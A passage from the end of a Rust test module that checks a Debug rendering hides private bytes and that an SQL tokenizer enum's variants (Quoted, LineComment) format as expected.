                    .collect();
                assert!(!compact.contains(&rendered));
            }
            assert!(output.contains("len"));
            assert!(!output.contains("bytes"));
            assert!(!output.contains("private"));
        }
        assert_eq!(format!("{:?}", Sql::Quoted(b'\'')), "Quoted");
        assert_eq!(format!("{:?}", Sql::Quoted(b'\"')), "Quoted");
        assert_eq!(format!("{:?}", Sql::LineComment), "LineComment");
    }
}
